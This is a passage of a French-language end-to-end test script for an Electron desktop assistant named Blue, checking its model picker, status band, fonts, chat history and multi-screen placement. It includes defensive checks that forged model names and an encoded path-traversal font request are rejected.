      const gta = await dire('cherche GTA6 dans youtube'), carteG = await carteD(), ouvertsG = await app.evaluate((e, n) => global.blueEtat.navigateur.systeme.slice(n), sysG);
      chk(/^J'ouvre YouTube sur « GTA6 »/.test(gta) && !/gta -/.test(gta) && !carteG && ouvertsG.join() === 'https://www.youtube.com/results?search_query=GTA6',
        'l\'IA d\'abord, une recherche qu\'elle rend abîmée (« gta - ») : Blue lit les mots de la personne (« GTA6 »), et ouvre YouTube dessus sans carte, puisque c\'est elle qui le demande', { gta: gta.slice(0, 200), carteG: carteG.slice(0, 80), ouvertsG });
      /* Chrome retiré par la personne : les réglages relus (comme au prochain démarrage), il ne revient pas */
      const f = lireCfg(); f.applications = f.applications.filter(a => a.nom !== 'Google Chrome'); fs.writeFileSync(path.join(donnees, 'blue.json'), JSON.stringify(f));
      const relus = await page.evaluate(async () => (await window.bureau.config()).applications.map(a => a.nom)), appsApres = (lireCfg().applications || []).map(a => a.nom);
      /* l'IA injoignable : la demande va aux règles du poste, sans dire la panne */
      const g = lireCfg(); g.ia = { url: 'http://127.0.0.1:9/v1/chat/completions', modeles: ['llama3.2'] }; fs.writeFileSync(path.join(donnees, 'blue.json'), JSON.stringify(g));
      const panneD = await dire('ouvre la calculatrice'), cartePanne = await carteD(); await annulerD();
      chk(marque && ['Calculatrice', 'Word', 'Bloc-notes'].every(n => appsD.includes(n)) && appsD.includes('Google Chrome') && appsD.length > 3
        && /^J'ouvre YouTube/.test(yt) && ouvertsD.join() === 'https://www.youtube.com/'
        && /J'ouvre cette application/.test(ch) && /Google Chrome/.test(carteCh) && /J'ouvre cette application/.test(calc) && /Calculatrice/.test(carteCalc) && lancesD.join() === 'Google Chrome,Calculatrice'
        && demandes.length === 3 && /^ouvre youtube sur mon navigateur chrome$/.test(demandes[0]) && /^ouvre chrome$/.test(demandes[1]) && /^ouvre la calculatrice$/.test(demandes[2])
        && !relus.includes('Google Chrome') && !appsApres.includes('Google Chrome')
        && /J'ouvre cette application/.test(panneD) && /Calculatrice/.test(cartePanne) && !/IA|service|joindre/i.test(panneD),
        'ses mots exacts, l\'IA d\'abord : chaque demande part vers elle, puis passe par les outils du poste (« ouvre youtube sur mon navigateur chrome » : YouTube ; « ouvre chrome » : Google Chrome, ajouté une fois aux applications d\'un blue.json d\'avant ; « ouvre la calculatrice », réécrite par elle : sa carte) ; Chrome retiré par la personne ne revient pas ; l\'IA injoignable laisse la demande aux règles du poste, sans dire sa panne',
        { appsD, marque, yt, ouvertsD, ch, carteCh: carteCh.slice(0, 160), calc, lancesD, demandes, relus, appsApres, panneD, cartePanne: cartePanne.slice(0, 160) });
      reglage();
      await Promise.all([page.waitForEvent('load'), app.evaluate(({ BrowserWindow }) => BrowserWindow.getAllWindows().find(w => /page\.html/.test(w.webContents.getURL())).webContents.reload())]);
      await page.waitForFunction(() => window.blue && document.getElementById('blueIle'), null, { timeout: 15000 });
    }
    console.log('═══ LE CHOIX DU MODÈLE (27/11/2026)');
    {
      /* le propriétaire, 27/11/2026 : « il faut implémenter un bouton comme dans claude web pour changer le modèle ia ».
         blue.json donne deux modèles : la page les reçoit avec leurs noms, le bouton les propose sous le champ, et le choix
         part par le pont jusqu'au service ; un nom que blue.json ne donne pas, forgé par la page, ne compte pas */
      fs.writeFileSync(path.join(donnees, 'blue.json'), JSON.stringify(Object.assign({}, BASE, { ia: Object.assign({}, BASE.ia, { modeles: ['llama3.2', 'mistralai/mistral-large-4-1t-a52b'] }) })));
      await Promise.all([page.waitForEvent('load'), app.evaluate(({ BrowserWindow }) => BrowserWindow.getAllWindows().find(w => /page\.html/.test(w.webContents.getURL())).webContents.reload())]);
      await page.waitForFunction(() => window.blue && document.getElementById('blueIle'), null, { timeout: 15000 });
      await page.evaluate(() => { localStorage.removeItem('blue.bureau.modele'); window.blue.nouvelle(); window.blue.etats.pinned = true; window.blue.ouvrir(); window.blue.ile.expand('prompt'); });
      /* sans le bouton (le code d'avant), chaque lecture rend du vide, et la vérification dit ✘ */
      const clicM = sel => page.evaluate(s => { const e = document.querySelector(s); if (e) e.click(); return !!e; }, sel);
      await page.waitForFunction(() => { const b = document.querySelector('#blueIle [data-r="modeleBtn"]'); return !b || !b.hidden; }, null, { polling: 100, timeout: 6000 }).catch(() => {});
      const etatM = await page.evaluate(async () => (await window.bureau.ia.etat()).modeles);
      const boutonM = await page.evaluate(() => { const b = document.querySelector('#blueIle [data-r="modeleBtn"]'); return { visible: !!b && !b.hidden, texte: b ? b.textContent : null }; });
      await clicM('#blueIle [data-r="modeleBtn"]'); await attendre(200);
      const itemsM = await page.evaluate(() => [...document.querySelectorAll('#blueIle [data-r="menuModele"] [data-modele]')].map(b => b.dataset.modele + '=' + b.querySelector('.blue-mm-n').textContent));
      await clicM('#blueIle [data-r="menuModele"] [data-modele="mistralai/mistral-large-4-1t-a52b"]'); await attendre(200);
      const c0 = cles.length, repM = await dire('Raconte-moi une histoire courte sur un phare');
      const vers = cles.slice(c0).map(x => x.modele);
      /* forgé par la page : un modèle que blue.json ne donne pas */
      const c1 = cles.length; await page.evaluate(() => window.bureau.ia.appeler([{ role: 'user', content: '<demande>Bonjour</demande>' }], true, 'forge-modele', false, 'gpt-intrus'));
      const forge = cles.slice(c1).map(x => x.modele);
      const garde = await page.evaluate(() => { const b = document.querySelector('#blueIle [data-r="modeleBtn"]'); return { cle: localStorage.getItem('blue.bureau.modele'), texte: b ? b.textContent : null }; });
      chk((etatM || []).map(m => m.id + '=' + m.nom).join() === 'llama3.2=llama3.2,mistralai/mistral-large-4-1t-a52b=Mistral Large 4' && boutonM.visible && boutonM.texte === 'Automatique'
        && itemsM.join() === '=Automatique,llama3.2=llama3.2,mistralai/mistral-large-4-1t-a52b=Mistral Large 4' && vers.join() === 'mistralai/mistral-large-4-1t-a52b' && !!repM
        && forge.join() === 'llama3.2' && garde.cle === 'mistralai/mistral-large-4-1t-a52b' && garde.texte === 'Mistral Large 4',
        'le bouton du choix du modèle : blue.json donne deux modèles, la page les reçoit avec leurs noms et les propose sous le champ ; le modèle choisi part par le pont jusqu\'au service ; un nom forgé par la page ne compte pas',
        { etatM, boutonM, itemsM, vers, repM: String(repM).slice(0, 120), forge, garde });
      await page.evaluate(() => localStorage.removeItem('blue.bureau.modele'));
      reglage();
      await Promise.all([page.waitForEvent('load'), app.evaluate(({ BrowserWindow }) => BrowserWindow.getAllWindows().find(w => /page\.html/.test(w.webContents.getURL())).webContents.reload())]);
      await page.waitForFunction(() => window.blue && document.getElementById('blueIle'), null, { timeout: 15000 });
    }
    console.log('═══ LA BULLE FLOTTANTE EST PARTIE, SUR LE BUREAU (04/12/2026)');
    {
      /* le propriétaire, le 04/12/2026 : « retire la fonctionalité "poser blue sur l'ecran" ». Sur le bureau : ni « Poser Blue
         sur l'écran » ni « Remettre Blue en haut » dans le menu de l'icône ; le message « flottant » ne pose plus Blue, rien
         n'écrit fenetre.json, la fenêtre garde l'écran de travail ; le pont n'a plus fenetre.mode, la page ni flotter() ni
         flottant(), la configuration plus « bulle » ; la fenêtre au premier plan couvre la bande sans exception (veilleDe
         n'a plus que trois arguments) */
      const bornesF = () => app.evaluate(({ BrowserWindow, screen }) => { const w = BrowserWindow.getAllWindows().find(x => /page\.html/.test(x.webContents.getURL())); return { b: w.getBounds(), wa: screen.getPrimaryDisplay().workArea }; });
      const egal = (b, c) => Math.abs(b.x - c.x) <= 1 && Math.abs(b.y - c.y) <= 1 && Math.abs(b.width - c.width) <= 1 && Math.abs(b.height - c.height) <= 1;
      const fenetreJson = () => fs.existsSync(path.join(donnees, 'fenetre.json'));
      await page.evaluate(() => { window.blue.etats.pinned = false; window.blue.fermer(); }); await attendre(400);
      /* le menu de l'icône, relu : Menu.buildFromTemplate noté (ses sous-menus aussi : on garde celui qui finit par « Quitter »),
         puis refait par un réglage récrit à l'identique */
      await app.evaluate(({ Menu }) => { if (!global.menusNotes) { const o = Menu.buildFromTemplate; global.menusNotes = []; Menu.buildFromTemplate = t => { global.menusNotes.push((t || []).map(x => x && (x.label || x.type))); return o.call(Menu, t); }; } global.menusNotes.length = 0; });
      await page.evaluate(async () => { const r = await window.bureau.reglages.lire(); await window.bureau.reglages.changer('pleinEcran', r.pleinEcran !== false); });
      const menu = await app.evaluate(() => (global.menusNotes || []).find(m => m.includes('Quitter')) || null);
      const f0 = await bornesF(), json0 = fenetreJson();
      /* le message que l'ancien menu envoyait */
      await app.evaluate(({ BrowserWindow }) => BrowserWindow.getAllWindows().find(x => /page\.html/.test(x.webContents.getURL())).webContents.send('flottant')); await attendre(700);
      const f1 = await bornesF();
      const pageF = await page.evaluate(async () => { const i = document.getElementById('blueIle'), r = i.getBoundingClientRect(), c = await window.bureau.config();
        return { api: ['flotter', 'flottant'].filter(k => k in window.blue), pont: 'fenetre' in window.bureau, bulle: 'bulle' in c, flottant: i.classList.contains('flottant'), rond: !!document.querySelector('.blue-rond'), haut: Math.round(r.top) }; });
      let E = null; try { E = require(path.join(__dirname, '..', 'bureau', 'ecrans.cjs')); } catch (e) { }
      const z = E && E.zoneBande({ x: 280, y: 0, width: 720, height: 490 }), vB = E ? E.veilleDe({ x: 0, y: 0, w: 1280, h: 760 }, z, {}, true) : null;
      chk(!!menu && menu.includes('Réglages') && !menu.some(l => /Poser Blue|Remettre Blue en haut/.test(l || ''))
        && egal(f0.b, f0.wa) && egal(f1.b, f0.wa) && !json0 && !fenetreJson()
        && !pageF.api.length && !pageF.pont && !pageF.bulle && !pageF.flottant && !pageF.rond && pageF.haut <= 6
        && !!E && E.veilleDe.length === 3 && !!vB && vB.couvert === true,
        'la bulle flottante est partie du bureau (04/12/2026, « retire la fonctionalité "poser blue sur l\'ecran" ») : ni « Poser Blue sur l\'écran » ni « Remettre Blue en haut » dans le menu de l\'icône ; le message « flottant » ne le pose plus, rien n\'écrit fenetre.json, la fenêtre garde l\'écran de travail ; ni fenetre.mode dans le pont, ni flotter() dans la page, ni « bulle » dans sa configuration ; la fenêtre au premier plan le couvre sans exception',
        { menu, f0: f0.b, f1: f1.b, wa: f0.wa, json0, pageF, veilleDe: E && E.veilleDe.length, vB });
    }
    console.log('═══ L\'ÎLE D\'APRÈS LA DYNAMIC ISLAND, SUR LE BUREAU (29/11/2026)');
    {
      /* le propriétaire, après les dix idées illustrées : « je valide tout ». Sur le bureau, ce qui dure se voit dans la
         bande : le prochain rappel, cinq minutes avant (un résumé neutre : son texte ne vient qu'à l'aperçu), la
         concentration (elle y reste pendant que Blue se fait discret, pas pendant le pilotage) ; le liseré suit le thème du
         système ; l'encoche d'un Mac se règle dans blue.json (la fenêtre monte alors de sa hauteur) */
      const bande = () => page.evaluate(() => { const i = document.getElementById('blueIle'), d = i.querySelector('.blue-direct'); return { mode: window.blue.ile.mode, vue: window.blue.ile.view, direct: d && !d.hidden ? d.textContent : '', tout: i.querySelector('.blue-compact').textContent, discret: window.blue.discret(), sombre: i.classList.contains('sombre') }; });
      const directs = async () => { await page.evaluate(async () => { if (window.blueBureau && window.blueBureau.directs) await window.blueBureau.directs(); }); await attendre(400); };
      await page.evaluate(() => { window.blue.etats.pinned = false; window.blue.fermer(); }); await attendre(600);
      /* un rappel dans trois minutes */
      const idR = await page.evaluate(async () => (await window.bureau.rappels.programmer({ quand: Date.now() + 3 * 60000, texte: 'Appeler le notaire pour la succession' })).id);
      await directs();
      const r1 = await bande();
      await page.evaluate(() => document.querySelector('#blueIle [data-r="compactO"]').focus()); await page.keyboard.press('ArrowDown'); await attendre(600);
      const r2 = await page.evaluate(() => ({ vue: window.blue.ile.view, titre: (document.querySelector('#blueIle [data-r="apT"]') || {}).textContent || '', detail: (document.querySelector('#blueIle [data-r="apD"]') || {}).textContent || '' }));
      await page.keyboard.press('Escape'); await attendre(300);
      await page.evaluate(id => window.bureau.rappels.annuler(id), idR); await directs(); await attendre(1900);
      const r3 = await bande();
      chk(r1.mode === 'compact' && /^Rappel · [0-3]:\d\d$/.test(r1.direct) && !/notaire|succession/i.test(r1.tout) && r2.vue === 'apercu' && /^Rappel · /.test(r2.titre) && r2.detail === 'Appeler le notaire pour la succession' && r3.direct === '' && r3.mode !== 'expanded',
        'un rappel à moins de cinq minutes se voit dans la bande, en résumé neutre (« Rappel · 2:59 ») ; son texte ne vient qu\'à l\'aperçu ; annulé, la bande se retire', { r1, r2, r3 });
      /* la concentration : dans la bande pendant qu'il se fait discret ; pas pendant le pilotage (discret total) */
      await page.evaluate(() => window.blue.ouvrir()); await attendre(400);
      await dire('Concentre-moi 25 minutes'); await attendre(2400); await directs();
      const c1 = await bande();
      await page.evaluate(() => window.blue.discret(true, true)); await attendre(300);
      const c2 = await bande();
      await page.evaluate(() => window.blue.discret(true, false)); await attendre(300);
      const c3 = await bande();
      await page.evaluate(() => window.blue.ouvrir()); await attendre(400);
      await dire('Arrête la concentration'); await directs();
      const c4 = await bande();
      chk(c1.discret === true && c1.mode === 'compact' && /^Concentration · 2[45]:\d\d$/.test(c1.direct) && c2.mode === 'hidden' && c3.mode === 'compact' && /^Concentration/.test(c3.direct) && c4.discret === false && c4.direct === '',
        'la concentration se lit dans la bande (le temps qui reste) pendant que Blue se fait discret ; pendant le pilotage, elle la quitte ; arrêtée, la bande n\'a plus rien', { c1, c2, c3, c4 });
      /* le liseré suit le thème du système (la fenêtre est transparente : son fond est le bureau) */
      await page.emulateMedia({ colorScheme: 'dark' }).catch(() => {}); await attendre(400);
      const l1 = await bande();
      await page.emulateMedia({ colorScheme: 'light' }).catch(() => {}); await attendre(400);
      const l2 = await bande();
      await page.emulateMedia({ colorScheme: null }).catch(() => {});
      /* l'encoche d'un Mac : réglée dans blue.json, la fenêtre du haut monte de sa hauteur, et la page la reçoit */
      const fichier = path.join(donnees, 'blue.json'), avantE = fs.readFileSync(fichier, 'utf8');
      const hautF = async () => { await app.evaluate(({ screen }) => screen.emit('display-metrics-changed', {}, screen.getPrimaryDisplay(), [])); await attendre(700); return app.evaluate(({ BrowserWindow }) => BrowserWindow.getAllWindows().find(x => /page\.html/.test(x.webContents.getURL())).getBounds().height); };
      fs.writeFileSync(fichier, JSON.stringify(Object.assign(JSON.parse(avantE), { encoche: { largeur: 180, hauteur: 30 } })));
      const hE = await hautF(), cfgE = await page.evaluate(async () => (await window.bureau.config()).encoche || null);
      fs.writeFileSync(fichier, avantE);
      const hS = await hautF(), cfgS = await page.evaluate(async () => (await window.bureau.config()).encoche || null);
      /* (02/12/2026) la fenêtre couvre l'écran de travail en haut comme posée ; l'encoche l'agrandit de sa hauteur */
      const waH = await app.evaluate(({ screen }) => screen.getPrimaryDisplay().workArea.height);
      chk(l1.sombre === true && l2.sombre === false && Math.abs(hE - (waH + 30)) <= 1 && /* à 125 %, l arrondi donne 31 */ cfgE && cfgE.largeur === 180 && cfgE.hauteur === 30 && hS === waH && cfgS === null,
        'l\'île reconnaît le thème sombre du système (sans liseré autour d\'elle depuis le 02/12/2026) ; l\'encoche d\'un Mac se règle dans blue.json : la fenêtre monte de sa hauteur et la page reçoit ses mesures ; sans réglage, rien', { l1: l1.sombre, l2: l2.sombre, hE, cfgE, hS, cfgS });
    }
    console.log('═══ SA POLICE, SUR LE BUREAU (29/11/2026)');
    {
      /* le propriétaire : « Geist partout ». Sur le bureau, la police vient de blue://bureau (assets/polices), comme ses images ;
         la liste des fichiers servis reste fermée (un autre nom n'est pas servi) */
      const nErrs = errs.length;
      const pol = await page.evaluate(async () => {
        const f = [...document.fonts].filter(x => /Geist/.test(x.family));
        await Promise.race([Promise.all(f.filter(x => x.style === 'normal').map(x => x.load().catch(() => null))), new Promise(r => setTimeout(r, 4000))]);
        const charge = u => typeof FontFace === 'function' ? Promise.race([new FontFace('Essai' + Math.random().toString(36).slice(2), 'url("' + u + '")').load().then(() => true, () => false), new Promise(r => setTimeout(() => r(null), 4000))]) : null;
        return { faces: f.length, chargees: f.filter(x => x.status === 'loaded').length, ile: getComputedStyle(document.getElementById('blueIle')).fontFamily, reponse: getComputedStyle(document.querySelector('#blueIle .blue-rep .blue-txt') || document.body).fontFamily,
          bon: await charge('blue://bureau/assets/polices/geist-latin-wght-italic.woff2'), autre: await charge('blue://bureau/assets/polices/autre.woff2'), hors: await charge('blue://bureau/assets/polices/geist-..%2F..%2Fmain.woff2') };
      });
      chk(pol.faces === 4 && pol.chargees >= 2 && /^"?Geist/.test(pol.ile) && /^"?Geist/.test(pol.reponse) && pol.bon === true && pol.autre === false && pol.hors === false,
        'sur le bureau, sa police (Geist) vient de blue://bureau, comme ses images ; un autre fichier de ce dossier n\'est pas servi', pol);
      /* les deux fichiers demandés exprès et refusés (404) ne sont pas des erreurs de script */
      await attendre(400);
      for (let k = errs.length - 1; k >= nErrs; k--) if (/404/.test(String(errs[k]))) errs.splice(k, 1);
    }
    console.log('═══ LA SUITE DU CHAT, SUR LE BUREAU (30/11/2026)');
    {
      /* le propriétaire, après les idées 11 à 18 illustrées : « apply all fixing ». Sur le bureau, les discussions se gardent
         d'un jour à l'autre (trente jours, dans les données de la page, sur le poste ; rien ne part) : Blue redémarré, la
         précédente est dans « Discussions », sous « Aujourd'hui », et se cherche ; le brouillon revient dans le champ */
      await page.evaluate(() => { window.blue.etats.pinned = true; window.blue.nouvelle(); window.blue.ouvrir(); }); await attendre(400);
      await dire('il est quelle heure ?');
      await page.fill('#blueQ', 'Prépare la réunion du lundi'); await attendre(600);
      /* un redémarrage : la session de la page s'efface (sans coucou), la page se recharge */
      await page.evaluate(() => { sessionStorage.clear(); sessionStorage.setItem('blue.bureau.coucou', '1'); });
      await Promise.all([page.waitForEvent('load'), app.evaluate(({ BrowserWindow }) => BrowserWindow.getAllWindows().find(w => /page\.html/.test(w.webContents.getURL())).webContents.reload())]);
      await page.waitForFunction(() => window.blue && window.blue.ile && document.getElementById('blueIle'), null, { timeout: 15000 }); await attendre(900);
      await page.evaluate(() => { window.blue.etats.pinned = true; window.blue.ouvrir(); }); await attendre(600);
      const champ = await page.evaluate(() => document.getElementById('blueQ').value);
      await page.click('#blueIle [data-r="discussions"]'); await attendre(600);
      const li = await page.evaluate(() => { const q = s => [...document.querySelectorAll('#blueIle ' + s)]; return { tete: (document.querySelector('#blueIle .blue-hist-tete span') || {}).textContent, groupes: q('.blue-hist-groupe').map(x => x.textContent), titres: q('.blue-hist-item strong').map(x => x.textContent) }; });
      await page.fill('#blueIle [data-r="histChercher"]', 'quelle heure', { timeout: 2000 }).catch(() => {}); await attendre(300);
      const ch = await page.evaluate(() => ({ titres: [...document.querySelectorAll('#blueIle .blue-hist-item strong')].map(x => x.textContent), mark: [...document.querySelectorAll('#blueIle .blue-hist-extrait mark')].map(x => x.textContent) }));
      await page.fill('#blueIle [data-r="histChercher"]', '', { timeout: 2000 }).catch(() => {});
      await page.evaluate(() => window.blue.ile.expand('prompt')); await attendre(300);
      await page.fill('#blueQ', ''); await attendre(500);
      chk(champ === 'Prépare la réunion du lundi' && li.tete === 'Sur cet ordinateur' && li.groupes[0] === 'Aujourd\'hui' && li.titres[0] === 'il est quelle heure ?' && ch.titres[0] === 'il est quelle heure ?' && ch.mark[0] === 'quelle heure',
        'sur le bureau, Blue redémarré : la discussion d\'avant est dans « Discussions » (sur cet ordinateur, sous « Aujourd\'hui »), elle se cherche, et le brouillon revient dans le champ', { champ, li, ch });
    }
    console.log('═══ L\'ÉCRAN OÙ IL VIT, LE PLEIN ÉCRAN, LA FENÊTRE DESSOUS, QUOI DE NEUF (02/12/2026)');
    {
      /* le propriétaire, le 02/12/2026 : « fais les idées 24 à 32 ». Sur le bureau : choisir l'écran où il vit (25 : le
         principal, celui de la souris, un écran nommé, la fenêtre ne bougeant que l'île fermée) ; devant un plein écran il se
         cache (24) ; sous la barre d'une application il ne sort pas de lui-même (31), la fenêtre au premier plan lue par le
         processus d'aide (sa place seulement) ; « Quoi de neuf » a ses lignes pour cette version (28) */
      let E = null; try { E = require(path.join(__dirname, '..', 'bureau', 'ecrans.cjs')); } catch (e) { }
      if (!E) chk(false, 'le module des écrans (bureau/ecrans.cjs) se charge');
      else {
        const D = [{ id: 7, label: 'DELL U2723QE', bounds: { x: 1280, y: 0, width: 1920, height: 1080 } }, { id: 3, label: '', bounds: { x: 0, y: 0, width: 1280, height: 800 } }, { id: 9, label: 'Projecteur', bounds: { x: -1024, y: 100, width: 1024, height: 768 } }];
        const l = E.ecransDe(D, 3), nom = e => e ? e.nom + (e.absent ? '!' : '') : null;
        const ordre = l.map(e => e.rang + ':' + e.nom + (e.principal ? '*' : '')).join('|');
        const choix = [E.choisirEcran(l, undefined), E.choisirEcran(l, 'principal'), E.choisirEcran(l, 'curseur', { x: 1500, y: 300 }), E.choisirEcran(l, 'curseur', { x: 3300, y: 300 }), E.choisirEcran(l, 'curseur', null), E.choisirEcran(l, 'dell'), E.choisirEcran(l, 'Projecteur'), E.choisirEcran(l, '3'), E.choisirEcran(l, 'écran 2'), E.choisirEcran(l, 'Samsung'), E.choisirEcran(l, '8')].map(nom).join('|');
        const z = E.zoneBande({ x: 280, y: 0, width: 720, height: 490 });
        const v = [E.veilleDe({ x: 0, y: 0, w: 1280, h: 800, plein: true }, z, {}), E.veilleDe({ x: 0, y: 0, w: 1280, h: 760 }, z, {}), E.veilleDe({ x: 0, y: 0, w: 1280, h: 760 }, z, { sousFenetre: false }), E.veilleDe({ x: 0, y: 0, w: 1280, h: 800, plein: true }, z, { pleinEcran: false }), E.veilleDe({ x: 0, y: 300, w: 600, h: 300 }, z, {}), E.veilleDe({ x: 0, y: 0, w: 200, h: 760 }, z, {}), E.veilleDe({ soi: true }, z, {}), E.veilleDe(null, z, {})].map(x => (x.plein ? 'P' : '-') + (x.couvert ? 'C' : '-')).join(' ');
        chk(ordre === '1:Projecteur|2:Écran 2*|3:DELL U2723QE' && choix === 'Écran 2|Écran 2|DELL U2723QE|DELL U2723QE|Écran 2|DELL U2723QE|Projecteur|DELL U2723QE|Écran 2|Écran 2!|Écran 2!'
          && z.x === 500 && z.width === 280 && z.height === 40 && v === 'P- -C -- -C -- -- -- --' && E.reglageEcran('') === 'principal' && E.reglageEcran('la souris') === 'curseur' && E.reglageEcran('DELL') === 'DELL',
          'l\'écran où il vit (l\'idée 25), seul dans Node : les écrans rangés de gauche à droite et nommés ; le principal sans réglage, celui de la souris (le plus proche hors de tout écran), un écran nommé par une partie de son nom ou son rang ; un écran absent laisse le principal et le dit ; la fenêtre au premier plan cache Blue en plein écran, ou le couvre quand elle passe sous la bande (un plein écran aussi, quand il ne s\'y cache plus), sauf réglage contraire', { ordre, choix, z, v });
      }
      /* « Quoi de neuf » : cette version a ses lignes (une version sans lignes ne dirait rien), sans tiret long */
      const ver = await app.evaluate(({ app }) => app.getVersion());
      const nv = await page.evaluate(() => window.blueBureau && window.blueBureau.nouveautes ? window.blueBureau.nouveautes() : null);
      const lignesV = nv && nv[ver];
      chk(Array.isArray(lignesV) && lignesV.length >= 3 && lignesV.every(x => typeof x === 'string' && x.length <= 160 && !/—/.test(x)),
        '« Quoi de neuf » (l\'idée 28) : la version ' + ver + ' a ses lignes, courtes et sans tiret long, que Blue dit une fois après la mise à jour', { ver, lignesV });
      /* devant un plein écran, sous une fenêtre : la lecture simulée de la fenêtre au premier plan */
      await page.evaluate(() => { window.blue.etats.pinned = false; window.blue.fermer(); }); await attendre(500);
      const veille = () => page.evaluate(() => window.blueBureau && window.blueBureau.veille ? window.blueBureau.veille() : null);
      const simuler = async (f, ms) => { await app.evaluate((x, f) => { global.blueEtat.veilleEssai = true; global.blueEtat.veilleSimulee = f; }, f); await attendre(ms || 1600); return veille(); };
      const W = await app.evaluate(({ screen }) => screen.getPrimaryDisplay().bounds);
      const vPlein = await simuler({ x: 0, y: 0, w: W.width, h: W.height, plein: true });
      const modePlein = await page.evaluate(() => [window.blue.ile.mode, Math.round(window.blue.ile.h.target)]);
      const vBarre = await simuler({ x: 0, y: 0, w: W.width, h: W.height - 40, plein: false });
      await page.evaluate(async () => { await window.bureau.reglages.changer('sousFenetre', false); }).catch(() => {}); await attendre(2600);
      const vSans = await veille();
      await page.evaluate(async () => { await window.bureau.reglages.changer('sousFenetre', true); }).catch(() => {}); await attendre(2600);
      const vAvec = await veille();
      const vLoin = await simuler({ x: 40, y: 400, w: 500, h: 300, plein: false });
      const vSoi = await simuler({ soi: true });
      const vRien = await simuler(null);
      chk(vPlein && vPlein.plein && !vPlein.couvert && modePlein[0] === 'hidden' && modePlein[1] === 0 && vBarre.couvert && !vBarre.plein && !vSans.couvert && vAvec.couvert && !vLoin.couvert && !vLoin.plein && !vSoi.couvert && !vSoi.plein && !vRien.couvert && !vRien.plein,
        'sur le bureau, la fenêtre au premier plan (lue chaque seconde) : en plein écran Blue se cache (l\'idée 24) ; sa barre sous la bande, il ne sort plus de lui-même (l\'idée 31 ; « sousFenetre » : false l\'en retire) ; plus bas, ou Blue lui-même, rien', { vPlein, modePlein, vBarre, vSans, vAvec, vLoin, vSoi, vRien });
      /* sous Linux, pour de vrai : une fenêtre X11 au bord haut (le focus du clavier, sans gestionnaire de fenêtres), lue par le
         processus d'aide ; puis une fenêtre de la taille de l'écran : un plein écran */
      if (process.platform === 'linux') {
        await app.evaluate(() => { delete global.blueEtat.veilleSimulee; global.blueEtat.veilleEssai = true; });
        const fenetreX = async (geo) => {
          const fx = require('child_process').spawn('python3', ['-c', FAUSSE_FENETRE].concat(geo.map(String), ['essai', 'Essai']), { stdio: ['pipe', 'pipe', 'pipe'] }), recus = []; let t = '';
          fx.stdout.setEncoding('utf8'); fx.stdout.on('data', d => { t += d; let i; while ((i = t.indexOf('\n')) >= 0) { try { recus.push(JSON.parse(t.slice(0, i))); } catch (e) { } t = t.slice(i + 1); } }); fx.on('error', () => {});
          for (let i = 0; i < 100 && !recus.some(x => x.pret); i++) await attendre(50);
          return fx;
        };
        const f1 = await fenetreX([0, 0, W.width, 120]); await attendre(3500);
        const x1 = await veille(), lu1 = await app.evaluate(() => global.blueEtat.veilleLue);
        f1.kill(); await attendre(2500);
        const x2 = await veille();
        const f2 = await fenetreX([0, 0, W.width, W.height]); await attendre(3000);
        const x3 = await veille(), mode3 = await page.evaluate(() => window.blue.ile.mode);
        f2.kill(); await attendre(2500);
        const x4 = await veille();
        chk(x1 && x1.couvert && !x1.plein && lu1 && lu1.y === 0 && lu1.w === W.width && !x2.couvert && x3.plein && mode3 === 'hidden' && !x4.plein && !x4.couvert,
          'sous Linux, pour de vrai : le processus d\'aide lit la fenêtre au premier plan (une fenêtre X11 au bord haut : Blue ne sort plus par-dessus ; de la taille de l\'écran : il se cache), et rien quand elle s\'en va', { x1, lu1, x2, x3, mode3, x4 });
      }
      await app.evaluate(() => { global.blueEtat.veilleEssai = false; delete global.blueEtat.veilleSimulee; }); await attendre(1500);
      /* l'écran où il vit : deux écrans simulés ; « mes écrans » les dit ; « vis sur l'écran 2 » (une carte) y met la fenêtre ;
         « suis ma souris d'un écran à l'autre » : la fenêtre suit le curseur, mais seulement l'île fermée */
      await app.evaluate((x, w) => { global.blueEtat.ecrans = [{ id: 1, label: '', bounds: w, workArea: w, primary: true }, { id: 2, label: 'Moniteur Essai', bounds: { x: w.x + w.width, y: 0, width: 1600, height: 900 }, workArea: { x: w.x + w.width, y: 0, width: 1600, height: 900 } }]; }, W);
      const bornes = () => app.evaluate(({ BrowserWindow }) => { const w = BrowserWindow.getAllWindows().find(x => /page\.html/.test(x.webContents.getURL())); return w.getBounds(); });
      let r = await dire('mes écrans');
      const liste = r;
      r = await dire('vis sur l\'écran 2'); const carteE = r; r = await confirmer(); await attendre(800);
      const b2 = await bornes();
      await app.evaluate((e, x) => { global.blueEtat.curseurSimule = { x: x, y: 300 }; }, W.x + W.width + 100);
      r = await dire('suis ma souris d\'un écran à l\'autre'); r = await confirmer();
      await app.evaluate((e, x) => { global.blueEtat.curseurSimule = { x: x, y: 300 }; }, W.x + 20); await attendre(1200);
      const bOuverte = await bornes();
      await page.evaluate(() => { window.blue.etats.pinned = false; window.blue.fermer(); }); await attendre(1500);
      const bFermee = await bornes();
      await page.evaluate(async () => { await window.bureau.reglages.changer('ecran', 'principal'); }).catch(() => {});
      await app.evaluate(() => { delete global.blueEtat.ecrans; delete global.blueEtat.curseurSimule; }); await attendre(1500);
      const b0 = await bornes();
      chk(/Écran 1 \(principal\)/.test(liste) && /Moniteur Essai/.test(liste) && liste.indexOf('Écran 1') < liste.indexOf('Moniteur Essai') && /Moniteur Essai/.test(carteE) && b2.x >= W.x + W.width && bOuverte.x >= W.x + W.width && bFermee.x < W.x + W.width && b0.x < W.x + W.width,
        'l\'écran où il vit (l\'idée 25) : « mes écrans » les dit, de gauche à droite ; « vis sur l\'écran 2 », après sa carte, y met Blue ; « suis ma souris d\'un écran à l\'autre » : il suit le curseur, l\'île fermée seulement', { liste: liste.slice(0, 300), carteE: carteE.slice(0, 200), b2, bOuverte, bFermee, b0 });
    }
    console.log('═══ L\'ESSAI DU 02/12/2026 : « OUVE YOUTUBE », L\'ACCUEIL, LA FENÊTRE');
    {
      /* le propriétaire : « ouve youtube dans mon navigateur » n'était pris par rien ; « pas besoin de "Blue · bureau" » */
      const avantS = await app.evaluate(() => global.blueEtat.navigateur.systeme.length);
      const ry = await dire('ouve youtube dans mon navigateur');
      const ouvertY = await app.evaluate((x, n) => global.blueEtat.navigateur.systeme.slice(n), avantS);
      const etiquette = await page.evaluate(() => { const m = document.querySelector('#blueIle [data-r="model"]'); return { texte: document.getElementById('blueIle').textContent.includes('Blue · bureau'), dit: m ? m.textContent.trim() : '', cache: !m || m.classList.contains('vide') || getComputedStyle(m).display === 'none' }; });
      /* sous le champ, le nom de l'IA quand elle est prête (la suite en a une), sinon rien ; jamais « Blue · bureau » */
